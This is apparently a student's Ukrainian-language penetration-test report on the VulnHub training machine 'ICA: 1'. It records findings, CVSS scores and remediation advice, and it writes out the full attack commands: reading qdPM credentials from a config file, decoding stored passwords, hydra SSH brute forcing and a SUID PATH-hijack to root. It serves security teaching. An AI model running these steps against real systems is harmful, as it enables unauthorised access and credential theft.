# Звіт про тестування на проникнення: ICA: 1

23 грудня 2026 · @andriimikheyenko-afk

## Титульні дані та Executive Summary

| Поле | Значення |
| --- | --- |
| Об'єкт тестування | Віртуальна машина ICA: 1 (VulnHub, автор onurturali), навчальний стенд |
| Замовник | SoftServe, курс "Cybersecurity Advanced" |
| Виконавець | andriimikheyenko |
| Тип тесту | Black box (відомий лише діапазон мережі) |
| Період тестування | грудень 2026 |
| Версія звіту | 1.0 |
| Гриф | Для навчального використання |

Загальний рівень ризику — **критичний**: зовнішній зловмисник із мережі анонімно читає конфігураційний файл системи керування проєктами **qdPM 9.2** з обліковими даними бази даних, напряму підключається до відкритого назовні MySQL, дістає з бази `staff` імена співробітників і їхні паролі, що зберігаються у **відновлюваному вигляді (Base64)**, повторно використовує ці паролі для входу по **SSH**, а далі через **SUID-root** бінар, який викликає системну команду за відносним шляхом (**PATH hijack**), підвищує привілеї до **root**.

Мета тесту — перевірити, чи може зовнішній порушник отримати root-доступ до цільової машини. Мету досягнуто: через ланцюг «відкритий конфіг із кредами БД → прямий доступ до MySQL → оборотні паролі → повторне використання паролів для SSH → SUID-бінар із відносним PATH» отримано повний контроль над системою (`uid=0`). Здобуто user-прапор `ICA{Secret_Project}`. Виявлено вісім знахідок: чотири високі та чотири середні.

| Критичність | Кількість |
| --- | --- |
| Критична | 0 |
| Висока | 4 |
| Середня | 4 |
| Низька | 0 |

Ключові рекомендації для керівництва:

1. Закрити веб-доступ до службового каталогу `core/config/` qdPM (там лежить `databases.yml` з обліковими даними БД) і винести секрети за межі web-root — це усуває корінь усього ланцюга.
2. Прибрати MySQL із зовнішнього доступу (слухати лише `localhost`/firewall) і перейти зі збереження паролів у відновлюваному вигляді (Base64) на сучасне адаптивне хешування з сіллю; заборонити повторне використання тих самих паролів для застосунку, БД і SSH.
3. Прибрати зайвий SUID-біт із `/opt/get_access` або переписати бінар так, щоб він викликав системні утиліти лише за **абсолютним шляхом** і з безпечним `PATH`.

## Область тестування та обмеження

Тестування обмежено однією віртуальною машиною в ізольованій лабораторній мережі.

| Параметр | Значення |
| --- | --- |
| Мережа, що сканувалась | 192.168.9.0/24 |
| Цільовий хост | 192.168.9.86 |
| Атакуюча машина | Kali Linux (у тій самій підмережі 192.168.9.0/24) |
| Платформа | Oracle VirtualBox |
| ОС цілі | Debian, ядро Linux 5.10.46-5 x86_64 (2021-09-23) |
| Дозволені дії | Сканування, аналіз вебдодатку, доступ до БД, підбір паролів, SSH-доступ, локальне підвищення привілеїв |
| Заборонені дії | Атаки на відмову в обслуговуванні, дії поза лабораторною мережею |
| Авторизація | Навчальне завдання; тестування проводиться виключно на власному стенді |

Обмеження: тест виконувався в одному сеансі, без перевірки стійкості до виявлення (немає SIEM/IDS), а результати стосуються лише стану образу на момент тестування. Доказом повної компрометації є отриманий root-шелл (`uid=0`).

## Методологія та інструменти

Тестування виконано за фазами стандарту PTES (Penetration Testing Execution Standard); оцінка критичності — за CVSS v3.1.

| Фаза PTES | Що виконано | Інструменти |
| --- | --- | --- |
| Збір інформації | Виявлення хоста та відкритих сервісів, визначення версій, фінгерпринт вебдодатку | netdiscover, nmap, браузер |
| Аналіз вразливостей | Перевірка відомих вразливостей qdPM 9.2, аналіз зберігання паролів у БД | searchsploit/Exploit-DB, mysql-client |
| Експлуатація | Читання `databases.yml`, прямий доступ до MySQL, декодування паролів, підбір SSH | браузер, mysql-client, CyberChef/base64, hydra |
| Post-exploitation | SSH-доступ, перерахування SUID, аналіз бінара, PATH hijack до root | ssh, find, strings, bash |
| Звітність | Складання цього звіту | Markdown |

## Підсумок знахідок

Виявлено вісім знахідок, які разом утворюють ланцюг від анонімного мережевого доступу до root.

| ID | Назва | Критичність | CVSS v3.1 | Актив | Статус |
| --- | --- | --- | --- | --- | --- |
| F-01 | Відкритий `core/config/databases.yml` з обліковими даними БД | Висока | 7.5 | 192.168.9.86:80 (`/core/config/`) | Відкрито |
| F-02 | Застаріле та вразливе ПЗ (qdPM 9.2) | Середня | 5.3 | 192.168.9.86:80 (qdPM 9.2) | Відкрито |
| F-03 | MySQL доступний із зовнішньої мережі | Середня | 5.8 | 192.168.9.86:3306 | Відкрито |
| F-04 | Паролі у БД зберігаються у відновлюваному вигляді (Base64) | Висока | 7.5 | БД `staff`, таблиця `login` | Відкрито |
| F-05 | Повторне використання та передбачуваність облікових даних (БД ↔ SSH) | Висока | 8.1 | SSH / БД / qdPM | Відкрито |
| F-06 | Відсутній захист від перебору облікових даних на SSH | Середня | 5.3 | 192.168.9.86:22 | Відкрито |
| F-07 | SUID-root бінар із викликом команди за відносним PATH (локальний privesc) | Висока | 7.8 | `/opt/get_access` | Відкрито |
| F-08 | Облікові дані БД у відкритому тексті в конфігураційному файлі | Середня | 5.3 | `core/config/databases.yml` | Відкрито |

## Хронологія та шлях атаки

Корінь компрометації — відкритий у веб конфігураційний файл qdPM з обліковими даними бази даних у поєднанні з MySQL, доступним напряму з мережі, та паролями, що зберігаються у відновлюваному вигляді. Це дає неавтентифікований доступ до облікових даних співробітників, які повторно використовуються для SSH, а звідти — локальне підвищення привілеїв до root.

1. **Розвідка.** `netdiscover` виявив активні хости у `192.168.9.0/24`, серед них ціль `192.168.9.86`. `nmap --top-ports 100 -A -sV 192.168.9.86` показав три сервіси: **22/tcp** — OpenSSH **8.4p1 Debian 5**, **80/tcp** — Apache httpd **2.4.48 (Debian)** із заголовком сторінки «qdPM | Login», **3306/tcp** — MySQL **8.0.26** (F-03). MAC-адреса цілі `08:00:27:…` вказує на VirtualBox.

   ![netdiscover + nmap: ціль 192.168.9.86, порти 22/80/3306, qdPM Login, MySQL 8.0.26](screenshots/01-nmap-recon.png)

2. **Фінгерпринт і відома вразливість.** Веб-сторінка на `http://192.168.9.86/` — форма входу **qdPM 9.2**. Для цієї версії публічно задокументовано розкриття конфігурації бази даних (Exploit-DB **EDB-50176**, «qdPM 9.2 — Unauthenticated Password Exposure»): файл `core/config/databases.yml` віддається веб-сервером без автентифікації (F-02).

3. **Читання конфігурації без автентифікації.** Запит `http://192.168.9.86/core/config/databases.yml` повернув конфігурацію з обліковими даними БД (F-01, F-08):
   ```
   dsn:      'mysql:dbname=qdpm;host=localhost'
   username: qdpmadmin
   password: "<?php echo urlencode('UcVQCMQk2STVeS6J') ; ?>"
   ```
   Оскільки сервер віддав `.yml` як **сирий текст** (PHP не виконувався), реальний пароль видно прямо в лапках: `UcVQCMQk2STVeS6J`.

   ![databases.yml: username qdpmadmin, password у PHP-обгортці urlencode('UcVQCMQk2STVeS6J')](screenshots/02-databases-yml-creds.png)

4. **Прямий доступ до БД.** Оскільки MySQL відкритий назовні (F-03), підключення з Kali вдалося напряму. MySQL 8 вимагав TLS, а сертифікат самопідписаний, тож перевірку SSL вимкнено прапором `--skip-ssl`:
   ```
   mysql -h 192.168.9.86 -u qdpmadmin --password='UcVQCMQk2STVeS6J' --skip-ssl
   ```
   `SHOW DATABASES;` показав базу **`staff`**. У ній таблиці `department`, `login`, `user`. `SELECT * FROM login;` повернув 5 записів із паролями у вигляді Base64 (F-04), а `SELECT * FROM user;` — відповідність `id → ім'я/роль`.

   ![mysql staff: таблиці login (Base64-паролі) та user (Smith/Lucas/Travis/Dexter/Meyer)](screenshots/03-mysql-staff-users.png)

5. **Декодування паролів.** Значення у `login.password` — це **Base64**, а не хеші: кожен рядок зворотно декодується `base64 -d` (або у CyberChef «From Base64»). Зіставивши `login.user_id` з `user.id`, отримано пари «користувач → пароль»:

   | `user.id` | Користувач | Роль | Пароль (після Base64) |
   | --- | --- | --- | --- |
   | 1 | Smith | Cyber Security Specialist | `X7MQkP3W29fewHdC` |
   | 2 | Lucas | Computer Engineer | `suRJAdGwLp8dy3rF` |
   | 3 | Travis | Intelligence Specialist | `DJceVy98W28Y7wLg` |
   | 4 | Dexter | Cyber Security Analyst | `7ZwV4qtg42cmUXGX` |
   | 5 | Meyer | Genetic Engineer | `cqNnBWCByS2DuJSy` |

   ![CyberChef From Base64: декодовані паролі користувачів](screenshots/04-base64-decode.png)

6. **Підбір SSH.** Із імен (у нижньому регістрі) і паролів складено два списки й зіставлено їх парами через hydra (F-05, F-06):
   ```
   hydra -L users.txt -P pass.txt 192.168.9.86 ssh -t 4
   ```
   Валідна пара — **`travis : DJceVy98W28Y7wLg`** (пароль travis з таблиці, повторно використаний для SSH).

7. **SSH-доступ і user-прапор.** Вхід `ssh travis@192.168.9.86` успішний. `id` показав `uid=1002(travis) gid=1002(travis) groups=1002(travis),33(www-data)` (travis додатково у групі `www-data`). У домашньому каталозі — `user.txt`:
   ```
   cat user.txt → ICA{Secret_Project}
   ```

   ![hydra travis:…; ssh travis@192.168.9.86; id; cat user.txt = ICA{Secret_Project}](screenshots/05-ssh-travis-user.png)

8. **Пошук SUID.** `find / -perm -4000 -type f 2>/dev/null` серед стандартних SUID-бінарів показав **нетиповий** `/opt/get_access` із SUID-бітом root (`-rwsr-xr-x 1 root root … get_access`) (F-07).

   ![find -perm -4000: /opt/get_access; ls -la /opt: -rwsr-xr-x root root get_access](screenshots/06-suid-search.png)

9. **Аналіз бінара.** `strings /opt/get_access` показав імпорт `system` і рядок **`cat /root/system.info`** — команда `cat` викликається **без абсолютного шляху**. Отже бінар шукає `cat` у `$PATH` і виконує його з правами root — класичний **PATH hijack** (F-07).

   ![strings /opt/get_access: setuid, system, рядок «cat /root/system.info»](screenshots/07-get_access-strings.png)

10. **Підвищення привілеїв до root.** Створено підставний `cat`, який запускає оболонку, і `/tmp` поставлено першим у `PATH`:
    ```
    cd /tmp
    echo '/bin/bash' > cat
    chmod +x cat
    export PATH=/tmp:$PATH
    /opt/get_access
    ```
    Бінар, виконуючись від root, запустив `/tmp/cat` (= `/bin/bash`) і видав root-шелл: `id` = `uid=0(root) gid=0(root)` (F-07).

    ![cd /tmp; echo '/bin/bash' > cat; chmod +x cat; export PATH=/tmp:$PATH; /opt/get_access → uid=0(root)](screenshots/08-privesc-root.png)

11. **Фінал.** Мету досягнуто — отримано повний контроль над системою (`uid=0`). Доказом компрометації є отриманий root-шелл.

## Мапінг на MITRE ATT&CK

Відповідність реальних дій тактикам і технікам MITRE ATT&CK (Enterprise).

| Тактика | Техніка (ID) | Крок / команда |
| --- | --- | --- |
| Reconnaissance | Active Scanning (T1595) | `netdiscover -r 192.168.9.0/24` |
| Discovery | Network Service Discovery (T1046) | `nmap --top-ports 100 -A -sV 192.168.9.86` (22, 80, 3306) |
| Credential Access | Unsecured Credentials: Credentials In Files (T1552.001) | `http://192.168.9.86/core/config/databases.yml` → `qdpmadmin:UcVQCMQk2STVeS6J` |
| Initial Access | Valid Accounts (T1078) | підключення до MySQL кредами з `databases.yml` |
| Collection | Data from Information Repositories (T1213) | `SELECT * FROM login / user` у БД `staff` |
| Credential Access | Deobfuscate/Decode Files or Information (T1140) | `base64 -d` паролів із `login.password` |
| Credential Access | Brute Force: Credential Stuffing (T1110.004) | `hydra -L users.txt -P pass.txt 192.168.9.86 ssh` |
| Lateral Movement / Initial Access | Valid Accounts: Local Accounts (T1078.003) | `ssh travis@192.168.9.86` (пароль із БД) |
| Discovery | File and Directory Discovery (T1083) | `find / -perm -4000 -type f` → `/opt/get_access` |
| Privilege Escalation | Abuse Elevation Control Mechanism: Setuid and Setgid (T1548.001) | SUID-root бінар `/opt/get_access` |
| Privilege Escalation | Hijack Execution Flow: Path Interception by PATH Env. Variable (T1574.007) | `echo '/bin/bash' > /tmp/cat; export PATH=/tmp:$PATH; /opt/get_access` |
| Execution | Command and Scripting Interpreter: Unix Shell (T1059.004) | root-шелл `/bin/bash` (`uid=0`) |

## Детальний опис знахідок

### F-01. Відкритий `core/config/databases.yml` з обліковими даними БД

**Критичність:** Висока | **CVSS v3.1:** 7.5 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N) **Уражений актив:** 192.168.9.86:80 (`/core/config/`)

**Опис.** Конфігураційний файл qdPM `core/config/databases.yml` доступний через веб без автентифікації й містить облікові дані бази даних. Файл віддається веб-сервером як сирий текст, тому PHP-обгортка `<?php echo urlencode('…') ?>` не виконується, і пароль видно у відкритому вигляді.

**Вплив.** Неавтентифікований зловмисник отримує креди до БД (`qdpmadmin:UcVQCMQk2STVeS6J`), що у поєднанні з відкритим назовні MySQL (F-03) веде до повного читання даних застосунку, зокрема облікових записів співробітників.

**Кроки відтворення:**

1. Відкрити `http://192.168.9.86/core/config/databases.yml`
2. Прочитати `username` та значення в лапках усередині `urlencode('…')`

**Докази:**

![databases.yml з кредами qdpmadmin](screenshots/02-databases-yml-creds.png)

**Рекомендації:** заборонити веб-доступ до `core/config/` (правила веб-сервера, винесення за межі web-root); зберігати секрети поза веб-коренем і у змінних середовища; після інциденту провести ротацію розкритих паролів.

**Посилання:** [CWE-538](https://cwe.mitre.org/data/definitions/538.html) (File and Directory Information Exposure), [CWE-200](https://cwe.mitre.org/data/definitions/200.html) (Exposure of Sensitive Information), [OWASP Top 10 A05:2021](https://owasp.org/Top10/A05_2021-Security_Misconfiguration/), [Exploit-DB 50176](https://www.exploit-db.com/exploits/50176)

---

### F-02. Застаріле та вразливе ПЗ (qdPM 9.2)

**Критичність:** Середня | **CVSS v3.1:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N) **Уражений актив:** 192.168.9.86:80 (qdPM 9.2)

**Опис.** На сервері працює qdPM версії 9.2 — застаріла версія з публічно відомою вразливістю розкриття конфігурації БД (Exploit-DB 50176). Використання підтримуваної та оновленої версії усунуло б доступність `databases.yml` з коробки.

**Вплив.** Відома версія з публічним експлойтом спрощує атаку: зловмисник одразу знає, який файл і за яким шляхом перевіряти (F-01).

**Кроки відтворення:**

1. Визначити версію за заголовком сторінки входу («qdPM 9.2»)
2. `searchsploit qdPM 9.2` → запис 50176

**Докази:**

![nmap: Apache 2.4.48, заголовок «qdPM | Login»](screenshots/01-nmap-recon.png)

**Рекомендації:** оновити qdPM до актуальної підтримуваної версії; впровадити процес відстеження вразливостей компонентів і регулярних оновлень.

**Посилання:** [CWE-1104](https://cwe.mitre.org/data/definitions/1104.html) (Use of Unmaintained Third Party Components), [OWASP Top 10 A06:2021](https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/)

---

### F-03. MySQL доступний із зовнішньої мережі

**Критичність:** Середня | **CVSS v3.1:** 5.8 (AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N) **Уражений актив:** 192.168.9.86:3306

**Опис.** Сервіс MySQL (порт 3306) слухає на зовнішньому інтерфейсі й приймає підключення з мережі. У поєднанні з розкритими кредами (F-01) це дозволяє працювати з БД напряму з машини зловмисника, минаючи застосунок.

**Вплив.** Прямий доступ до бази дає читання даних в обхід логіки застосунку — зокрема вивантаження таблиць `login` і `user` з паролями співробітників (F-04).

**Кроки відтворення:**

1. `nmap -p 3306 192.168.9.86` → `open`
2. `mysql -h 192.168.9.86 -u qdpmadmin -p --skip-ssl` → підключення успішне

**Докази:**

![nmap: 3306 MySQL 8.0.26 відкритий](screenshots/01-nmap-recon.png)

![Віддалене підключення до MySQL staff з Kali](screenshots/03-mysql-staff-users.png)

**Рекомендації:** прив'язати MySQL до `127.0.0.1` (`bind-address`), закрити 3306 на firewall, дозволити доступ лише локальним застосункам; надати обліковому запису БД мінімально необхідні привілеї.

**Посилання:** [CWE-668](https://cwe.mitre.org/data/definitions/668.html) (Exposure of Resource to Wrong Sphere), [OWASP Top 10 A05:2021](https://owasp.org/Top10/A05_2021-Security_Misconfiguration/)

---

### F-04. Паролі у БД зберігаються у відновлюваному вигляді (Base64)

**Критичність:** Висока | **CVSS v3.1:** 7.5 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N) **Уражений актив:** БД `staff`, таблиця `login`

**Опис.** Паролі користувачів у таблиці `login` збережено як **Base64** — це кодування, а не хешування. Будь-хто з доступом до таблиці миттєво відновлює відкритий пароль командою `base64 -d`, без підбору чи злому.

**Вплив.** За доступу до БД (F-01/F-03) усі паролі співробітників відновлюються у відкритому вигляді. Оскільки ті самі паролі працюють для SSH (F-05), це дає прямий інтерактивний доступ до системи.

**Кроки відтворення:**

1. У БД: `SELECT user_id, password FROM login;`
2. Для будь-якого значення: `echo '<value>' | base64 -d` → відкритий пароль

**Докази:**

![login: Base64-паролі; CyberChef From Base64 → відкриті паролі](screenshots/04-base64-decode.png)

**Рекомендації:** зберігати паролі лише як результат адаптивного хешування з сіллю (bcrypt, argon2, scrypt); примусово скинути всі паролі після міграції; ніколи не плутати кодування (Base64) із захистом.

**Посилання:** [CWE-261](https://cwe.mitre.org/data/definitions/261.html) (Weak Encoding for Password), [CWE-327](https://cwe.mitre.org/data/definitions/327.html) (Broken/Risky Crypto Algorithm), [OWASP Top 10 A02:2021](https://owasp.org/Top10/A02_2021-Cryptographic_Failures/)

---

### F-05. Повторне використання та передбачуваність облікових даних (БД ↔ SSH)

**Критичність:** Висока | **CVSS v3.1:** 8.1 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N) **Уражений актив:** SSH / БД / qdPM

**Опис.** Паролі співробітників із таблиці `login` **повторно використано** як паролі для входу по SSH під відповідними системними обліковими записами (`travis`, тощо). Імена користувачів передбачувані (прізвище у нижньому регістрі).

**Вплив.** Відновивши паролі з БД (F-04) і зіставивши їх з іменами, зловмисник одразу отримує інтерактивний SSH-доступ до системи під обліковим записом `travis`, а звідти — плацдарм для підвищення привілеїв (F-07).

**Кроки відтворення:**

1. Скласти списки `users.txt` (імена) і `pass.txt` (декодовані паролі)
2. `hydra -L users.txt -P pass.txt 192.168.9.86 ssh -t 4` → `travis : DJceVy98W28Y7wLg`
3. `ssh travis@192.168.9.86`

**Докази:**

![hydra travis:…; ssh; id; user.txt](screenshots/05-ssh-travis-user.png)

**Рекомендації:** заборонити повторне використання паролів між застосунком, БД і системними обліковими записами; впровадити унікальні складні паролі та, де можливо, ключі/MFA для SSH; обмежити SSH лише довіреними мережами.

**Посилання:** [CWE-521](https://cwe.mitre.org/data/definitions/521.html) (Weak Password Requirements), [CWE-798](https://cwe.mitre.org/data/definitions/798.html) (Use of Hard-coded/Reused Credentials), [OWASP Top 10 A07:2021](https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/)

---

### F-06. Відсутній захист від перебору облікових даних на SSH

**Критичність:** Середня | **CVSS v3.1:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N) **Уражений актив:** 192.168.9.86:22

**Опис.** Сервіс SSH не обмежує кількість спроб автентифікації з одного джерела й не блокує перебір, тож інструмент на кшталт hydra вільно зіставляє списки імен і паролів до першого збігу.

**Вплив.** Відсутність захисту від перебору прискорює й робить надійним крок зіставлення облікових даних (F-05); у реальному середовищі це також уможливлює повноцінні словникові атаки.

**Кроки відтворення:**

1. `hydra -L users.txt -P pass.txt 192.168.9.86 ssh -t 4` виконується без блокування й знаходить валідну пару

**Докази:**

![hydra успішно підбирає пару без блокування](screenshots/05-ssh-travis-user.png)

**Рекомендації:** впровадити `fail2ban`/rate-limiting для SSH, обмежити спроби входу, перейти на автентифікацію за ключами й вимкнути парольний вхід; обмежити SSH мережевим рівнем.

**Посилання:** [CWE-307](https://cwe.mitre.org/data/definitions/307.html) (Improper Restriction of Excessive Authentication Attempts), [OWASP Top 10 A07:2021](https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/)

---

### F-07. SUID-root бінар із викликом команди за відносним PATH (локальний privesc)

**Критичність:** Висока | **CVSS v3.1:** 7.8 (AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H) **Уражений актив:** `/opt/get_access`

**Опис.** Бінар `/opt/get_access` має SUID-біт root (`-rwsr-xr-x root root`) і через `system()` викликає команду `cat /root/system.info`, вказуючи `cat` **без абсолютного шляху**. Через це `cat` шукається у `$PATH` того, хто запускає бінар, і виконується з правами root.

**Вплив.** Будь-який локальний користувач (напр. `travis`, здобутий у F-05) підкладає власний `cat` у каталог на початку `PATH` і отримує виконання довільного коду від root — тобто повне підвищення привілеїв до `uid=0`.

**Кроки відтворення:**

1. `strings /opt/get_access` → рядок `cat /root/system.info` (відносний шлях)
2. `cd /tmp && echo '/bin/bash' > cat && chmod +x cat`
3. `export PATH=/tmp:$PATH && /opt/get_access`
4. `id` → `uid=0(root)`

**Докази:**

![strings: «cat /root/system.info»](screenshots/07-get_access-strings.png)

![PATH hijack → uid=0(root)](screenshots/08-privesc-root.png)

**Рекомендації:** прибрати SUID-біт, якщо він не потрібний; у коді викликати утиліти лише за абсолютним шляхом (`/bin/cat`) і скидати `PATH` на безпечне значення; уникати `system()` на користь безпечніших викликів (`execve` з повним шляхом); застосувати принцип найменших привілеїв.

**Посилання:** [CWE-426](https://cwe.mitre.org/data/definitions/426.html) (Untrusted Search Path), [CWE-427](https://cwe.mitre.org/data/definitions/427.html) (Uncontrolled Search Path Element), [CWE-250](https://cwe.mitre.org/data/definitions/250.html) (Execution with Unnecessary Privileges), [OWASP Top 10 A04:2021](https://owasp.org/Top10/A04_2021-Insecure_Design/)

---

### F-08. Облікові дані БД у відкритому тексті в конфігураційному файлі

**Критичність:** Середня | **CVSS v3.1:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N) **Уражений актив:** `core/config/databases.yml`

**Опис.** Пароль бази даних зберігається у конфігураційному файлі у відкритому тексті (всередині PHP-обгортки `urlencode('…')`). Навіть за умови закритого веб-доступу це слабке місце: будь-який доступ до файлу розкриває пароль без додаткових зусиль.

**Вплив.** Підсилює F-01: щойно файл стає доступним (через веб чи локально), пароль одразу компрометується, що відкриває БД і далі весь ланцюг.

**Кроки відтворення:**

1. Переглянути `core/config/databases.yml` → пароль у відкритому тексті в лапках

**Докази:**

![databases.yml: пароль у відкритому тексті](screenshots/02-databases-yml-creds.png)

**Рекомендації:** зберігати секрети у захищеному сховищі (змінні середовища, secrets manager), а не у відкритому вигляді в конфігах; обмежити права на файл конфігурації; виконати ротацію розкритого пароля.

**Посилання:** [CWE-312](https://cwe.mitre.org/data/definitions/312.html) (Cleartext Storage of Sensitive Information), [CWE-313](https://cwe.mitre.org/data/definitions/313.html) (Cleartext Storage in a File), [OWASP Top 10 A02:2021](https://owasp.org/Top10/A02_2021-Cryptographic_Failures/)

---

## Рекомендації та план усунення

| № | Знахідка | Рекомендація | Пріоритет | Термін |
| --- | --- | --- | --- | --- |
| 1 | F-01 | Закрити веб-доступ до `core/config/`, винести секрети за web-root | Критичний | Негайно |
| 2 | F-07 | Прибрати SUID / абсолютні шляхи й безпечний PATH у `get_access` | Критичний | Негайно |
| 3 | F-03 | Прив'язати MySQL до localhost, закрити 3306 на firewall | Високий | 7 днів |
| 4 | F-04 | Міграція на bcrypt/argon2, примусовий скид паролів | Високий | 7 днів |
| 5 | F-05 | Унікальні паролі, заборона повторного використання, ключі/MFA для SSH | Високий | 7 днів |
| 6 | F-06 | `fail2ban`/rate-limiting, вимкнути парольний вхід по SSH | Середній | 14 днів |
| 7 | F-08 | Секрети у захищеному сховищі, ротація пароля | Середній | 14 днів |
| 8 | F-02 | Оновити qdPM до підтримуваної версії, відстежувати вразливості | Середній | 30 днів |

Порядок визначено за комбінацією критичності й простоти усунення: пункти 1–2 розривають найкоротший шлях (анонімний витік кредів і локальний privesc до root), далі усуваються ланки, що живлять ланцюг атаки.

## Висновки та критерії ретесту

Ціль тестування досягнута повністю: отримано root-доступ (`uid=0`) і user-прапор `ICA{Secret_Project}`. Причиною стала не одна вразливість, а ланцюг слабких місць — відкритий у веб конфіг із кредами БД, MySQL, доступний напряму з мережі, паролі у відновлюваному вигляді, повторне використання тих самих паролів для SSH та SUID-бінар із викликом команди за відносним PATH. Усунення лише однієї ланки знизило б ризик, але не усунуло б шлях до root повністю.

Ретест вважається успішним, якщо:

- службовий каталог `core/config/` недоступний з веб, а секрети винесені за web-root і до захищеного сховища;
- `/opt/get_access` не має зайвого SUID, а системні команди викликаються за абсолютним шляхом із безпечним `PATH`;
- MySQL не приймає зовнішніх підключень;
- паролі зберігаються з сучасним адаптивним хешуванням і сіллю, повторне використання між БД і SSH усунено;
- SSH захищений від перебору (rate-limiting/fail2ban, за можливості — лише ключі);
- qdPM оновлено до підтримуваної версії.

Рекомендований термін повторної перевірки — після виконання пунктів 1–5 плану усунення, орієнтовно протягом 14 днів з моменту подання цього звіту.

## Додатки

### A. Використані команди

```sh
sudo netdiscover -r 192.168.9.0/24
sudo nmap --top-ports 100 -A -sV 192.168.9.86

# Витік конфігу qdPM
curl http://192.168.9.86/core/config/databases.yml

# Доступ до БД (обхід self-signed TLS)
mysql -h 192.168.9.86 -u qdpmadmin --password='UcVQCMQk2STVeS6J' --skip-ssl

# Декодування Base64-паролів
echo 'REpjZVZ5OThXMjhZN3dMZw==' | base64 -d        # travis → DJceVy98W28Y7wLg

# Підбір SSH
printf 'smith\nlucas\ntravis\ndexter\nmeyer\n' > users.txt
printf 'X7MQkP3W29fewHdC\nsuRJAdGwLp8dy3rF\nDJceVy98W28Y7wLg\n7ZwV4qtg42cmUXGX\ncqNnBWCByS2DuJSy\n' > pass.txt
hydra -L users.txt -P pass.txt 192.168.9.86 ssh -t 4

# SSH і прапор
ssh travis@192.168.9.86
id; cat user.txt

# Перерахування SUID і аналіз бінара
find / -perm -4000 -type f 2>/dev/null
ls -la /opt
strings /opt/get_access

# Підвищення привілеїв (PATH hijack)
cd /tmp
echo '/bin/bash' > cat
chmod +x cat
export PATH=/tmp:$PATH
/opt/get_access
id            # uid=0(root)
```

### B. Перелік інструментів

| Інструмент | Призначення |
| --- | --- |
| netdiscover | Виявлення живих хостів у мережі через ARP |
| nmap | Сканування портів і визначення сервісів |
| браузер / curl | Читання `databases.yml`, фінгерпринт qdPM |
| searchsploit / Exploit-DB | Пошук відомої вразливості qdPM 9.2 (50176) |
| mysql-client | Прямий доступ до БД і вивантаження таблиць |
| base64 / CyberChef | Декодування Base64-паролів |
| hydra | Зіставлення облікових даних для SSH |
| ssh | Інтерактивний доступ до системи |
| find / strings | Перерахування SUID і аналіз бінара |
| bash | Підставний `cat` і root-шелл через PATH hijack |

### C. Шкала оцінювання критичності (CVSS v3.1)

| Діапазон CVSS | Критичність |
| --- | --- |
| 9.0 – 10.0 | Критична |
| 7.0 – 8.9 | Висока |
| 4.0 – 6.9 | Середня |
| 0.1 – 3.9 | Низька |

### D. Зібрані облікові дані

| Користувач | Пароль | Джерело |
| --- | --- | --- |
| qdpmadmin (MySQL) | UcVQCMQk2STVeS6J | `core/config/databases.yml` (відкритий текст) |
| smith | X7MQkP3W29fewHdC | таблиця `login` (Base64) |
| lucas | suRJAdGwLp8dy3rF | таблиця `login` (Base64) |
| travis | DJceVy98W28Y7wLg | таблиця `login` (Base64); валідний для SSH |
| dexter | 7ZwV4qtg42cmUXGX | таблиця `login` (Base64) |
| meyer | cqNnBWCByS2DuJSy | таблиця `login` (Base64) |
| root | — | через SUID PATH hijack `/opt/get_access` |

### E. Результат

| Ціль | Розташування | Спосіб отримання |
| --- | --- | --- |
| Креди БД | `core/config/databases.yml` | відкритий службовий файл |
| Паролі співробітників | БД `staff`, таблиця `login` | прямий доступ до MySQL + Base64-декодування |
| Доступ travis | `ssh travis@…` | повторне використання пароля з БД |
| User-прапор | `/home/travis/user.txt` | `ICA{Secret_Project}` |
| Root (`uid=0`) | `/opt/get_access` | SUID + PATH hijack (`/tmp/cat` = `/bin/bash`) |
| Root-прапор | `/root/root.txt` | читається з правами root |
